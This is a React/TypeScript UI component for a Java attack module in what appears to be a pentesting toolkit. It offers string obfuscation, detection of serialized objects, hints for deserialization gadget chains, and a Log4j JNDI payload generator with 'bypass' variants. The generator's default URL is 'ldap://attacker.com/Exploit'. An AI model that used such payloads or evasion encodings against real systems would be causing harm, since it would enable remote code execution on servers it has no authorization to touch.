import { useState } from "react";
import { Actions, Field, ModulePanel, OutputBox, RunPanel, SelectField } from "../../components/ui";
import { api } from "../api/commands";
import type { ModuleViewProps } from "../types";

export function JavaModule({ activeTab, hideTabs = true }: ModuleViewProps) {
  return (
    <ModulePanel tabs={[
      { id: "unicode", label: "Unicode" }, { id: "charcode", label: "CharCode" },
      { id: "serial", label: "反序列化" }, { id: "gadget", label: "Gadget" }, { id: "log4j", label: "Log4j" },
    ]} defaultTab="unicode" activeTab={activeTab} hideTabs={hideTabs} layout="generator" render={(tab) => {
      if (tab === "unicode") return <RunPanel inputLabel="字符串" buttonLabel="Java Unicode 编码" outputLabel="结果" onRun={(i) => api.javaUnicodeEncode(i)} rows={3} />;
      if (tab === "charcode") return <CharcodePanel />;
      if (tab === "serial") return <RunPanel inputLabel="Hex (aced0005...) 或 Base64 (rO0AB...)" buttonLabel="检测" outputLabel="分析" onRun={(i) => api.javaSerialDetect(i)} rows={4} />;
      if (tab === "gadget") return <GadgetPanel />;
      return <Log4jPanel />;
    }} />
  );
}

function CharcodePanel() {
  const [input, setInput] = useState("Runtime");
  const [style, setStyle] = useState("char");
  const [output, setOutput] = useState("");
  return (
    <>
      <SelectField label="风格" value={style} onChange={setStyle} options={[
        { value: "char", label: "(char) 拼接" }, { value: "byte", label: "byte[]" },
        { value: "hex", label: "\\x Hex" }, { value: "fromcharcode", label: "JS fromCharCode" }, { value: "concat", label: "字符串拼接" },
      ]} />
      <Field label="输入" value={input} onChange={setInput} rows={2} />
      <Actions><button type="button" onClick={async () => setOutput(await api.javaCharcodeBuild(input, style))}>生成</button></Actions>
      <OutputBox label="Java 编码" value={output} />
    </>
  );
}

function GadgetPanel() {
  const [library, setLibrary] = useState("commons-collections");
  const [output, setOutput] = useState("");
  return (
    <>
      <SelectField label="库/框架" value={library} onChange={setLibrary} options={[
        { value: "commons-collections", label: "CommonsCollections" }, { value: "commons-beanutils", label: "CommonsBeanutils" },
        { value: "fastjson", label: "Fastjson" }, { value: "jackson", label: "Jackson" }, { value: "spring", label: "Spring" }, { value: "all", label: "全部" },
      ]} />
      <Actions><button type="button" onClick={async () => setOutput(await api.javaGadgetHints(library))}>查看 Gadget 链</button></Actions>
      <OutputBox label="Gadget 提示" value={output} />
    </>
  );
}

function Log4jPanel() {
  const [jndi, setJndi] = useState("ldap://attacker.com/Exploit");
  const [variant, setVariant] = useState("all");
  const [output, setOutput] = useState("");
  return (
    <>
      <Field label="JNDI URL" value={jndi} onChange={setJndi} rows={1} />
      <SelectField label="变体" value={variant} onChange={setVariant} options={[
        { value: "basic", label: "基础" }, { value: "bypass", label: "绕过" }, { value: "lookup", label: "Lookup 协议" }, { value: "all", label: "全部" },
      ]} />
      <Actions><button type="button" onClick={async () => setOutput(await api.log4jPayloadBuild(jndi, variant))}>生成</button></Actions>
      <OutputBox label="Log4j Payload" value={output} />
    </>
  );
}
